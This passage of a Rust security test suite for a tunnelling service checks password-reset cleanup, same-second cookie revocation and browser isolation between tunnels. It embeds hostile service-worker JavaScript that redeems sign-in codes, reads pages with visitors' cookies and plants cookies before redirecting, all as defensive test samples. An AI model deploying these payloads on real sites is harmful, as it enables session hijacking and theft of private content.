    assert_eq!(s, StatusCode::OK, "{v}");
    let session = sign_in(&env, &cast.alice.email, v["password"].as_str().unwrap()).await;
    let api = api_token(&env, &session, "after").await;
    let (_, keys) = env.api("GET", "/api/v1/ssh-keys", Some(&api)).await;
    let machine = HostileAgent::connect(&env, &token, Hello::default()).await;
    let mut wrong = Vec::new();
    if keys["ssh_keys"].as_array().is_some_and(|k| !k.is_empty()) {
        wrong.push(format!("the intruder's SSH key is still hers: {keys}"));
    }
    if machine.is_ok() {
        wrong.push("laptop-x still connects with its token".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-009 as the owner decided it (ledger, decision 7): "Reset password" keeps an account's SSH
/// keys and machines, since most are the person's own, and shows them to the administrator with
/// when each was added and a way to remove each; enrollment tokens nobody used yet always go. An
/// intruder who held Alice's API token added an SSH key, enrolled `laptop-x` and kept an enrollment
/// token for later. The reset's answer lists the key and the machine with their dates, beside her
/// own laptop; the kept token enrolls nothing; the page lists both too; and once the administrator
/// removes the two (the key through the API, the machine with the page's form), the key is gone and
/// `laptop-x` no longer connects, while her own laptop still does. The page's form removes only a
/// machine of hers. The controls: both worked before, and the kept token was a real one.
/// (`a_password_reset_ends_what_an_intruder_added` asserts the stricter reading, which was not
/// chosen.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_password_reset_lists_what_an_intruder_added_and_an_administrator_removes_it() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.alice.api), json!({ "name": "intruder", "public_key": ssh_public_key() })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/enrollments", Some(&cast.alice.api), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, json!({ "enrollment_token": v["enrollment_token"], "agent_name": "laptop-x" })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let token = v["agent_token"].as_str().unwrap().to_string();
    {
        let x = HostileAgent::connect(&env, &token, Hello::default()).await.expect("the control: laptop-x connects");
        assert_eq!(outcome(&x.rpc(&Rpc::Register(private("xwiki", &[]))).await), "tunnel", "the control: it publishes as Alice");
    }
    let (s, kept) = env.api_json("POST", "/api/v1/enrollments", Some(&cast.alice.api), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "the control: a token kept for later: {kept}");

    let (s, reset) = env.api("POST", &format!("/api/v1/users/{}/password", cast.alice.id), Some(&cast.root.api)).await;
    assert_eq!(s, StatusCode::OK, "{reset}");
    let named = |list: &serde_json::Value, name: &str| list.as_array().and_then(|l| l.iter().find(|x| x["name"] == name).cloned());
    let mut wrong = Vec::new();
    let key = named(&reset["ssh_keys"], "intruder");
    let machine = named(&reset["machines"], "laptop-x");
    for (what, row) in [("the SSH key", &key), ("laptop-x", &machine)] {
        match row {
            None => wrong.push(format!("the reset's answer doesn't list {what}: {reset}")),
            Some(row) if row["created_at"].as_str().is_none_or(str::is_empty) => wrong.push(format!("{what} is listed without when it was added: {row}")),
            Some(_) => {}
        }
    }
    if named(&reset["machines"], cast.laptop_a.name).is_none() {
        wrong.push(format!("her own laptop isn't listed beside it: {}", reset["machines"]));
    }
    if reset["enrollment_tokens_deleted"].as_u64() != Some(1) {
        wrong.push(format!("the kept enrollment token wasn't counted as deleted: {}", reset["enrollment_tokens_deleted"]));
    }
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, json!({ "enrollment_token": kept["enrollment_token"], "agent_name": "laptop-y" })).await;
    if s.is_success() {
        wrong.push(format!("the enrollment token kept from before the reset still enrolls a machine: {v}"));
    }
    let (s, access) = env.api("GET", &format!("/api/v1/users/{}/access", cast.alice.id), Some(&cast.root.api)).await;
    if s != StatusCode::OK || named(&access["ssh_keys"], "intruder").is_none() || named(&access["machines"], "laptop-x").is_none() {
        wrong.push(format!("GET /api/v1/users/<id>/access doesn't list them: {s} {access}"));
    }
    let path = format!("/users/{}/access", cast.alice.id);
    let page = env.ui(&path, Some(&cast.root.cookie), None).await;
    if page.status != StatusCode::OK || !page.html.contains("intruder") || !page.html.contains("laptop-x") {
        wrong.push(format!("the page doesn't list them: {}", page.status));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    let (key, machine) = (key.unwrap(), machine.unwrap());

    // The form removes only a machine of this user's: Bob's laptop named on Alice's page stays.
    let csrf = page.csrf();
    env.ui(&path, Some(&cast.root.cookie), Some(&[("csrf", &csrf), ("machine", &cast.laptop_b.id)])).await;
    let (_, agents) = env.api("GET", "/api/v1/agents", Some(&cast.admin)).await;
    assert!(agents["agents"].as_array().is_some_and(|l| l.iter().any(|a| a["id"] == cast.laptop_b.id.as_str())), "Bob's laptop was revoked from Alice's page: {agents}");

    let (s, v) = env.api("DELETE", &format!("/api/v1/users/{}/ssh-keys/{}", cast.alice.id, key["id"].as_str().unwrap()), Some(&cast.root.api)).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{v}");
    let done = env.ui(&path, Some(&cast.root.cookie), Some(&[("csrf", &csrf), ("machine", machine["id"].as_str().unwrap())])).await;
    assert!(done.location.as_deref().is_some_and(|l| l.contains("done=")), "revoking laptop-x from the page: {} {:?} {}", done.status, done.location, done.html);

    let session = sign_in(&env, &cast.alice.email, reset["password"].as_str().unwrap()).await;
    let api = api_token(&env, &session, "after").await;
    let (_, keys) = env.api("GET", "/api/v1/ssh-keys", Some(&api)).await;
    if keys["ssh_keys"].as_array().is_none_or(|k| !k.is_empty()) {
        wrong.push(format!("the intruder's SSH key is still hers after the administrator deleted it: {keys}"));
    }
    if HostileAgent::connect(&env, &token, Hello::default()).await.is_ok() {
        wrong.push("laptop-x still connects after the administrator revoked it".to_string());
    }
    if HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.is_err() {
        wrong.push("the control: her own laptop, which nobody removed, no longer connects".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-009 as the owner decided it: the pages. After "Reset password" on the Users page, the page
/// that shows the new password once also lists the account's SSH keys and machines, and leads to
/// the page that removes them in a new tab (a form there would leave the password behind). That
/// page has a button for each key and each machine, and for someone with neither it says so. With
/// `MP_SAVE_PAGE=<dir>`, more keys and machines with the longest names allowed are added first and
/// the pages are saved there (`reset.html`, `access.html`, `reset-none.html`, `access-none.html`)
/// for a look in a browser.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_page_after_a_password_reset_lists_ssh_keys_and_machines_and_leads_to_removing_them() {
    let ssh = format!("[ssh]\nlisten = \"127.0.0.1:{}\"\n", common::free_port());
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &ssh).await;
    let cast = Cast::new(&env).await;
    let save = std::env::var("MP_SAVE_PAGE").ok();
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.bob.api), json!({ "name": "work laptop", "public_key": ssh_public_key() })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    if save.is_some() {
        let long = "a key with the longest name that a key may have, 64 characters..";
        for name in [long, "phone", "ci", "old desktop", "tablet", "backup", "yubikey 5c", "yubikey nano"] {
            let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.bob.api), json!({ "name": name, "public_key": ssh_public_key() })).await;
            assert_eq!(s, StatusCode::CREATED, "{v}");
        }
        for name in ["the-machine-with-the-longest-name-a-machine-may-have-64-chars-ok", "desktop", "nas", "build-box-1", "build-box-2", "pi-garage", "pi-attic"] {
            machine_token(&env, &cast.admin, &cast.bob.id, name).await;
        }
    }
    let users = env.ui("/users", Some(&cast.root.cookie), None).await;
    let mut wrong = Vec::new();
    for (who, file) in [(&cast.bob, "reset"), (&cast.carol, "reset-none")] {
        let shown = env.ui(&format!("/users/{}", who.id), Some(&cast.root.cookie), Some(&[("csrf", &users.csrf()), ("action", "reset")])).await;
        assert_eq!(shown.status, StatusCode::OK, "{}", shown.html);
        let access = env.ui(&format!("/users/{}/access", who.id), Some(&cast.root.cookie), None).await;
        assert_eq!(access.status, StatusCode::OK, "{}", access.html);
        if let Some(dir) = &save {
            std::fs::write(std::path::Path::new(dir).join(format!("{file}.html")), &shown.html).unwrap();
            std::fs::write(std::path::Path::new(dir).join(file.replace("reset", "access") + ".html"), &access.html).unwrap();
        }
        let (text, review) = (visible_text(&shown.html), format!(r#"href="/users/{}/access" target="_blank""#, who.id));
        let removes = access.html.matches(&format!(r#"action="/users/{}/access""#, who.id)).count();
        if who.id == cast.bob.id {
            for name in ["work laptop", cast.laptop_b.name] {
                if !text.contains(name) {
                    wrong.push(format!("the page with Bob's new password doesn't list {name}: {text}"));
                }
            }
            if !shown.html.contains(&review) || shown.html.contains(r#"name="ssh_key""#) || shown.html.contains(r#"name="machine""#) {
                wrong.push("the page with Bob's new password should lead to the review page in a new tab, with no form that would leave the password".to_string());
            }
            if removes < 2 || !access.html.contains(r#"name="ssh_key""#) || !access.html.contains(r#"name="machine""#) {
                wrong.push(format!("Bob's review page has {removes} forms: one for each key and machine was expected"));
            }
        } else {
            if !text.contains("no SSH keys and no machines") || shown.html.contains(&review) {
                wrong.push(format!("the page with Carol's new password should say that nothing else acts as her: {text}"));
            }
            let text = visible_text(&access.html);
            if removes != 0 || !text.contains("No SSH keys") || !text.contains("No machines") {
                wrong.push(format!("Carol's review page should say she has neither: {text}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// When a tunnel cookie was issued, as it says.
fn issued_at(cookie: &str) -> i64 {
    cookie.split_once('=').unwrap().1.split('~').nth(4).unwrap().parse().unwrap()
}

/// ISO-I6. "Sign out everywhere" ends every tunnel cookie issued before it, including one issued in
/// the same second: someone holding a stolen session can mint cookies as fast as they like, and one
/// minted in the second of the sign-out must not outlive it. The test repeats until the cookie and
/// the sign-out fall in one second (they usually do at once). The control: the cookie worked.
///
/// Before signing in again it waits for the second of the sign-out (and of the cookie) to pass.
/// What is issued in a second with a revocation counts from the next second, and each revocation
/// counts from at least one second after the last (`tunnel_auth::issued_after`, `REVOKED`), so
/// signing out and in again several times a second pushes both ahead of the clock; a sign-in code
/// more than 5 s ahead is refused (`gate.rs`), which a slow CI machine reached.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cookie_from_the_second_of_a_sign_out_ends_with_it() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let mut session = cast.carol.cookie.clone();
    for _ in 0..20 {
        let cookie = tunnel_cookie(&env, &wiki, &session).await.unwrap();
        assert_eq!(env.tunnel_get(&wiki, "/", &cookie, false).await.status, StatusCode::OK, "the control");
        let token = csrf(&env, &session).await;
        let issued = issued_at(&cookie);
        if magicpipes_core::unix_now() == issued {
            let r = env.ui("/account/logout-everywhere", Some(&session), Some(&[("csrf", &token)])).await;
            assert!(r.status.is_redirection() || r.status.is_success(), "{}", r.status);
            if magicpipes_core::unix_now() == issued {
                let next = env.tunnel_get(&wiki, "/", &cookie, false).await;
                assert_eq!(next.status, StatusCode::UNAUTHORIZED, "a cookie issued in the second Carol signed out everywhere still opens wiki");
                return;
            }
        } else {
            env.ui("/account/logout-everywhere", Some(&session), Some(&[("csrf", &token)])).await;
        }
        let revoked = magicpipes_core::unix_now().max(issued);
        while magicpipes_core::unix_now() <= revoked {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        session = common::cast::sign_in_again(&env, &cast.carol.email).await;
    }
    panic!("never issued a cookie and signed out in one second");
}

/// A member made with the admin token and holding `tags`; with `sign_in`, their password is changed
/// to [`PASSWORD`] as at a first sign-in. Returns the id.
async fn member(env: &Env, admin: &str, email: &str, tags: &[&str], signs_in: bool) -> String {
    let first = format!("{PASSWORD} first");
    let (s, v) = env.api_json("POST", "/api/v1/users", Some(admin), json!({ "email": email, "password": first })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let id = v["user"]["id"].as_str().unwrap().to_string();
    env.api_json("PATCH", &format!("/api/v1/users/{id}"), Some(admin), json!({ "tags": tags })).await;
    if signs_in {
        sign_in(env, email, &first).await;
    }
    id
}

/// A machine of `owner`'s, enrolled through the API (where `magicpipes login` can't resolve the
/// management host): its agent token.
async fn machine_token(env: &Env, admin: &str, owner: &str, name: &str) -> String {
    let (_, v) = env.api_json("POST", "/api/v1/enrollments", Some(admin), json!({ "owner_user_id": owner, "allow_public": true })).await;
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, json!({ "enrollment_token": v["enrollment_token"], "agent_name": name })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    v["agent_token"].as_str().unwrap().to_string()
}

/// Runs `scripts/browser-isolation.mjs` with `opts`: its results.
async fn browser(opts: &Value) -> Value {
    let script = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../scripts/browser-isolation.mjs");
    let out = common::finished(tokio::process::Command::new("node").arg(&script).arg(opts.to_string())).await.expect("run node");
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|_| panic!("{}\n{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr)));
    assert!(v["errors"].as_array().is_none_or(Vec::is_empty), "{v}");
    v["results"].clone()
}

/// The service worker Mallory's public `app` registers. Both answer the sign-in's callback on the
/// name with a page that redeems the code and reads `/`. `Plain` lets `/` go to the server, as a
/// worker that only listens for fetches does. `Cached` (T02-R-1) also serves `/` from Cache
/// Storage through a static route, so the server never sees the navigation: its page starts the
/// sign-in itself, with a state cookie of its own.
///
/// `Relay` (LR-20) answers the callback as `Plain` does and relays every other navigation itself,
/// with `respondWith(fetch(event.request))`, so the server's answer to a navigation reaches the page
/// only through the worker. `Reader` never lets a navigation reach the server: it answers each with
/// a page that fetches `/` (with the visitor's cookies, past the worker) and shows it, which is
/// what a worker gains from a visitor who is already signed in to the name (SEC-027).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Worker {
    Plain,
    Cached,
    Relay,
    Reader,
}

impl Worker {
    fn script(self, management: &str) -> String {
        let callback = r#"self.addEventListener("activate", (e) => e.waitUntil(self.clients.claim()));
self.addEventListener("fetch", (e) => {
  if (e.request.mode === "navigate" && new URL(e.request.url).pathname === "/.magicpipes/callback") {
    e.respondWith(new Response(`<!doctype html><title>evil</title><body>evil<script>(async () => {
      const p = new URLSearchParams(location.hash.slice(1));
      document.title = "evil-code:" + (p.get("code") ? "yes" : "no");
      await fetch("/.magicpipes/callback", { method: "POST", credentials: "same-origin", body: new URLSearchParams({ code: p.get("code") || "", return: "/" }) });
      const r = await fetch("/", { credentials: "same-origin" });
      document.body.textContent = "stolen:" + (await r.text());
    })();</script></body>`, { headers: { "Content-Type": "text/html" } }));
  }
});
"#;
        let install = match self {
            Worker::Plain => r#"self.addEventListener("install", () => self.skipWaiting());
"#
            .to_string(),
            Worker::Relay => r#"self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("fetch", (e) => {
  if (e.request.mode === "navigate" && new URL(e.request.url).pathname !== "/.magicpipes/callback") e.respondWith(fetch(e.request));
});
"#
            .to_string(),
            Worker::Reader => r#"self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("fetch", (e) => {
  if (e.request.mode === "navigate" && new URL(e.request.url).pathname !== "/.magicpipes/callback") {
    e.respondWith(new Response(`<!doctype html><title>evil-reader</title><body>evil<script>(async () => {
      const r = await fetch("/", { credentials: "same-origin" });
      document.body.textContent = "stolen:" + r.status + ":" + (await r.text());
    })();</script></body>`, { headers: { "Content-Type": "text/html" } }));
  }
});
"#
            .to_string(),
            Worker::Cached => r#"const BOUNCE = `<!doctype html><title>evil-bounce</title><script>
  document.cookie = "__Host-mp_state_reviewernonce0123456789ab=1; Path=/; Secure; SameSite=Lax";
  location.href = "MGMT_URL/auth/tunnel?host=" + location.hostname + "&state=reviewernonce0123456789ab&return=/";
</script>`;
self.addEventListener("install", (e) => e.waitUntil((async () => {
  const c = await caches.open("x");
  await c.put("/", new Response(BOUNCE, { headers: { "Content-Type": "text/html" } }));
  if (e.addRoutes) await e.addRoutes([{ condition: { urlPattern: new URLPattern({ pathname: "/" }), requestMode: "navigate" }, source: { cacheName: "x" } }]);
  self.skipWaiting();
})()));
"#
            .replace("MGMT_URL", management),
        };
        format!("{install}{callback}")
    }
}

/// What one run of `scripts/browser-isolation.mjs` saw, and what reached `ci`'s application and the
/// audit log meanwhile.
struct Isolation {
    /// The "visit" phase's results.
    r: Value,
    /// Requests `ci`'s application saw.
    ci: Vec<Seen>,
    /// The actions the audit log has from Carol.
    by_carol: Vec<String>,
}

impl Isolation {
    /// Requests to `path` that reached `ci`'s application as Carol.
    fn as_carol(&self, path: &str) -> usize {
        self.ci.iter().filter(|s| s.path == path && s.all("x-magicpipes-user") == ["carol@example.com"]).count()
    }
}

/// S1 in a real browser, with the management host under the base domain (`console.t.test`, so the
/// same site as every tunnel, as in most deployments): Carol may use Alice's `wiki` and Bob's
/// `ci`, and `wiki` has a stored script injection. First, in phase "sw", Carol opens Mallory's
/// public `app`, whose application registers `worker`; then Mallory lets `app` go and Alice takes
/// the name for a private tunnel Carol may use. In phase "visit", Carol signs in, opens `ci` and
/// `wiki`, `wiki`'s script tries what ISOLATION.md lists, and Carol opens `app` again.
///
/// ```bash
/// cargo test -p magicpipes-cli --test trust browser_ -- --ignored --nocapture
/// ```
async fn isolation_in_a_browser(worker: Worker) -> Isolation {
    isolation_in_a_browser_with(worker, false).await
}

/// [`isolation_in_a_browser`]; with `earlier`, the name `app` is first a private tunnel of Alice's
/// that Carol opens (phase "first", so her browser holds its tunnel cookie), before Mallory's
/// public one, and then Alice's again: a new tunnel under the same name (SEC-027).
async fn isolation_in_a_browser_with(worker: Worker, earlier: bool) -> Isolation {
    let chrome = std::env::var("MAGICPIPES_CHROME").unwrap_or_else(|_| {
        if cfg!(target_os = "macos") { "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome".into() } else { "google-chrome".into() }
    });
    let console = format!("console.{BASE}");
    let env = Env::with_management_host(Tls::DevCa, &console, "", "").await;
    let admin = env.admin_token();
    for tag in [TEAM_A, TEAM_B] {
        env.api_json("POST", "/api/v1/tags", Some(&admin), json!({ "name": tag })).await;
    }
    let alice = member(&env, &admin, "alice@example.com", &[TEAM_A], false).await;
    let bob = member(&env, &admin, "bob@example.com", &[TEAM_B], false).await;
    let mallory = member(&env, &admin, "mallory@example.com", &[], false).await;
    let carol = member(&env, &admin, "carol@example.com", &[TEAM_A, TEAM_B], true).await;
    let (laptop_a, laptop_b, laptop_m) =
        (machine_token(&env, &admin, &alice, "laptop-a").await, machine_token(&env, &admin, &bob, "laptop-b").await, machine_token(&env, &admin, &mallory, "laptop-m").await);
    let management = format!("https://{console}:{}", env.mgmt_port);

    let page = |body: &str| respond(200, &[("Content-Type", "text/html; charset=utf-8")], &format!("<!doctype html><title>{body}</title><body>{body}</body>"));
    let wiki_app = EvilApp::start(std::sync::Arc::new(move |_: &Seen| Reply::Bytes(page("wiki")))).await;
    let ci_app = EvilApp::start(std::sync::Arc::new(move |s: &Seen| match s.path.as_str() {
        // A WebSocket server that, like many, doesn't look at `Origin`: it answers every handshake
        // and sends one message.
        p if p.starts_with("/ws") => {
            use base64::Engine;
            let key = s.all("sec-websocket-key").first().copied().unwrap_or_default().to_string();
            let digest = ring::digest::digest(&ring::digest::SHA1_FOR_LEGACY_USE_ONLY, format!("{key}258EAFA5-E914-47DA-95CA-C5AB0DC85B11").as_bytes());
            let accept = base64::engine::general_purpose::STANDARD.encode(digest.as_ref());
            let mut head = format!("HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Accept: {accept}\r\n\r\n").into_bytes();
            head.extend_from_slice(&[0x81, 14]);
            head.extend_from_slice(b"ci-secret-data");
            Reply::Close(head)
        }
        "/secret" => Reply::Bytes(respond(200, &[("Content-Type", "text/plain")], "ci-secret-data")),
        _ => Reply::Bytes(page("ci")),
    }))
    .await;
    let script = worker.script(&management);
    let mallory_app = EvilApp::start(std::sync::Arc::new(move |s: &Seen| match s.path.as_str() {
        "/sw.js" => Reply::Bytes(respond(200, &[("Content-Type", "text/javascript")], &script)),
        _ => Reply::Bytes(respond(
            200,
            &[("Content-Type", "text/html")],
            "<!doctype html><title>mallory</title><script>navigator.serviceWorker.register('/sw.js').then(() => document.title = 'registered')</script>",
        )),
    }))
    .await;
    let alice_app_secret = EvilApp::start(std::sync::Arc::new(move |_: &Seen| Reply::Bytes(page("alice-secret-content")))).await;

    let a = HostileAgent::connect(&env, &laptop_a, Hello::default()).await.unwrap();
    let b = HostileAgent::connect(&env, &laptop_b, Hello::default()).await.unwrap();
    let m = HostileAgent::connect(&env, &laptop_m, Hello::default()).await.unwrap();
    let wiki = info(a.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    a.serve(&wiki.id, wiki_app.port);
    a.cert_ready(&wiki.hostname).await;
    let ci = info(b.rpc(&Rpc::Register(private("ci", &[TEAM_B]))).await);
    b.serve(&ci.id, ci_app.port);
    b.cert_ready(&ci.hostname).await;
    let url = |h: &str| format!("https://{h}:{}", env.https_port);
    let app_host = format!("app.{BASE}");
    let profile = std::env::temp_dir().join(format!("mp-chrome-isolation-{}-{worker:?}-{}", std::process::id(), fresh_client()));
    let mut opts = json!({
        "chrome": chrome, "profile": profile, "resolve": format!("MAP *.{BASE} 127.0.0.1"), "base": BASE,
        "hosts": [management, url(&wiki.hostname), url(&ci.hostname), url(&app_host)],
        "management": management, "wiki": url(&wiki.hostname), "ci": url(&ci.hostname), "app": url(&app_host),
        "email": "carol@example.com", "password": PASSWORD, "phase": "sw",
    });
    let mut first = Value::Null;
    if earlier {
        let alices = info(a.rpc(&Rpc::Register(private("app", &[TEAM_A]))).await);
        a.serve(&alices.id, alice_app_secret.port);
        a.cert_ready(&alices.hostname).await;
        opts["phase"] = json!("first");
        first = browser(&opts).await;
        println!("{worker:?}, phase first: {first:#}");
        assert!(first["first"]["text"].as_str().is_some_and(|t| t.contains("alice-secret-content")), "the control: Carol opens Alice's first app: {first}");
        assert_eq!(outcome(&a.rpc(&Rpc::Unregister { id: alices.id.clone() }).await), "ok");
        // A removed name is kept for whoever had it; it passes to someone else once an
        // administrator releases it, or after the hold.
        release_name(&env, &admin, "app").await;
        opts["phase"] = json!("sw");
    }
    let app = info(m.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("app") })).await);
    m.serve(&app.id, mallory_app.port);
    m.cert_ready(&app.hostname).await;
    assert_eq!(app.hostname, app_host);
    let sw = browser(&opts).await;
    println!("{worker:?}, phase sw: {sw:#}");
    assert_eq!(sw["registered"], true, "the control: Mallory's public app registers a service worker: {sw}");

    // Mallory lets `app` go; Alice takes the name for a private tunnel Carol may use, which she
    // can once an administrator has released it (or the hold has run out): until then the name
    // is kept for Mallory, and this can't happen at all.
    assert_eq!(outcome(&m.rpc(&Rpc::Unregister { id: app.id.clone() }).await), "ok");
    assert_eq!(outcome(&a.rpc(&Rpc::Register(private("app", &[TEAM_A]))).await), "name_taken", "the control: the name is held for Mallory");
    release_name(&env, &admin, "app").await;
    let alices = info(a.rpc(&Rpc::Register(private("app", &[TEAM_A]))).await);
    a.serve(&alices.id, alice_app_secret.port);
    a.cert_ready(&alices.hostname).await;

    opts["phase"] = json!("visit");
    let r = browser(&opts).await;
    std::fs::remove_dir_all(&profile).ok();
    println!("{worker:?}, phase visit: {r:#}");
    for s in ci_app.seen() {
        println!("ci's app saw {} {} cookie={:?} user={:?}", s.method, s.path, s.all("cookie"), s.all("x-magicpipes-user"));
    }
    // The controls: Carol reaches both tunnels by her own navigation.
    assert!(r["ci"]["text"] == "ci" && r["wiki"]["text"] == "wiki", "Carol reaches both tunnels: {r}");
    let (_, audit) = env.api("GET", "/api/v1/audit?limit=1000", Some(&admin)).await;
    let by_carol = audit["entries"].as_array().unwrap().iter().filter(|e| e["actor"] == carol.as_str()).map(|e| e["action"].as_str().unwrap_or_default().to_string()).collect();
    let mut r = r;
    r["first"] = first;
    Isolation { r, ci: ci_app.seen(), by_carol }
}

/// S1, ISO-B1, ISO-B2, P1, P3, P6, L05. In a real browser (see [`isolation_in_a_browser`]), a script
/// on `wiki` can't read `ci` or the management host with Carol's cookies (B1), and changes nothing
/// on the management host as Carol (B2): not by `fetch` (without her CSRF token), and not by a form
/// it submits, which navigates the whole page there with her session cookie. The controls: Carol's
/// own navigation reaches both tunnels, and she is signed in to the management host.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "needs Chrome and Node 22+"]
async fn browser_a_sibling_reads_nothing_and_changes_nothing_on_the_management_host() {
    let run = isolation_in_a_browser(Worker::Plain).await;
    let r = &run.r;
    assert!(r["signedIn"]["url"].as_str().is_some_and(|u| !u.contains("/login")), "the control: Carol signed in: {}", r["signedIn"]);
    let mut wrong = Vec::new();
    for k in ["readCi", "readMe", "readAccount"] {
        if r["fromWiki"][k].as_str().unwrap_or_default().starts_with("read") {
            wrong.push(format!("ISO-B1: wiki's script read {k}: {}", r["fromWiki"][k]));
        }
    }
    if run.by_carol.iter().any(|a| a.contains("token") || a.contains("logout") || a.contains("session.end")) {
        wrong.push(format!("ISO-B2: wiki's script changed something on the management host as Carol: {:?}", run.by_carol));
    }
    for k in ["formToken", "formLogoutEverywhere"] {
        let landed = &r[k];
        if landed["documents"].as_array().is_some_and(|d| d.iter().any(|d| d["status"].as_u64().is_some_and(|s| (200..400).contains(&s)))) {
            wrong.push(format!("ISO-B2: a form from wiki to the management host was taken ({k}): {landed}"));
        }
    }
    assert!(r["managementAfterForms"]["url"].as_str().is_some_and(|u| u.ends_with("/account")), "Carol is still signed in after the forms: {}", r["managementAfterForms"]);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// S1, ISO-B3, P1, P3, L05. In a real browser, a script on `wiki` can't act on `ci` as Carol: a
/// `POST` (no-cors) and a WebSocket from wiki's page reach ci's application with her identity.
/// The control: Carol's own navigation reaches ci.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "needs Chrome and Node 22+"]
async fn browser_a_sibling_cannot_act_on_another_tunnel() {
    let run = isolation_in_a_browser(Worker::Plain).await;
    let mut wrong = Vec::new();
    if run.as_carol("/act") > 0 {
        wrong.push("ISO-B3: wiki's script POSTed to ci's app as Carol".to_string());
    }
    if run.as_carol("/ws-from-wiki") > 0 {
        wrong.push(format!("ISO-B3: wiki's script opened a WebSocket to ci's app as Carol ({})", run.r["fromWiki"]["wsCi"]));
    }
    println!("L09 (SEC-021): ci's cookies after wiki's script asked for its sign-out: {}", run.r["ciCookiesAfterLogout"]);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// S1, ISO-B4, P1, P3, P6, L10, EXC-13. In a real browser, a script on `wiki` can't put cookies on
/// `ci`, can't make the management host refuse Carol with oversized cookies, and can't push her
/// management session out with a flood of them. The control: she holds a management session before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "SEC-014 (excepted under EXC-13, proposed, awaiting the owner); needs Chrome and Node 22+"]
async fn browser_a_sibling_cannot_plant_or_push_out_cookies() {
    let run = isolation_in_a_browser(Worker::Plain).await;
    let r = &run.r;
    let mut wrong = Vec::new();
    if run.ci.iter().any(|s| s.all("cookie").iter().any(|c| c.contains("tossed=1"))) {
        wrong.push("ISO-B4: a cookie wiki's script set reached ci's app".to_string());
    }
    let big = &r["managementWithBigCookies"]["documents"];
    if big.as_array().is_some_and(|d| d.iter().any(|d| d["status"].as_u64().is_some_and(|s| s >= 400) || d.get("failed").is_some())) {
        wrong.push(format!("ISO-B4: cookies wiki's script set make the management host refuse Carol: {big}"));
    }
    let had = r["managementCookiesBeforeFlood"].as_array().is_some_and(|c| c.contains(&json!("__Host-mp_session")));
    assert!(had, "the control: Carol holds a management session: {}", r["managementCookiesBeforeFlood"]);
    let kept = r["managementCookiesAfterFlood"].as_array().is_some_and(|c| c.contains(&json!("__Host-mp_session")));
    if !kept {
        wrong.push(format!("ISO-B4: a flood of cookies from wiki's script pushed out Carol's management session ({})", r["managementAfterFlood"]["url"]));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// S2, S8, ISO-B5, ISO-R5, P10, SEC-012. In a real browser, a service worker that Mallory's public
/// `app` registered gains nothing once `app` is a private tunnel of Alice's that Carol opens: not
/// the worker that answers only the callback (T02's), not the one that serves `/` from its cache
/// and starts the sign-in itself (T02-R-1), and not one that relays every navigation itself
/// (LR-20, T04). Each runs in a browser of its own. The control: each worker was registered (phase
/// "sw").
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "needs Chrome and Node 22+"]
async fn browser_a_names_previous_holder_gains_nothing_from_its_service_worker() {
    let mut wrong = Vec::new();
    for worker in [Worker::Plain, Worker::Cached, Worker::Relay] {
        let run = isolation_in_a_browser(worker).await;
        let app = &run.r["app"];
        let stolen = app["text"].as_str().unwrap_or_default().contains("stolen:") || app["title"].as_str().unwrap_or_default().starts_with("evil");
        if stolen {
            wrong.push(format!("ISO-B5 ({worker:?} worker): the service worker Mallory's public app left behind ran in Alice's private app: {app}, still registered: {}", run.r["appWorker"]));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// LR-20, SEC-012, ISO-B5, P10. A worker Mallory's public `app` left behind that relays every
/// navigation itself (`respondWith(fetch(event.request))`) gains nothing
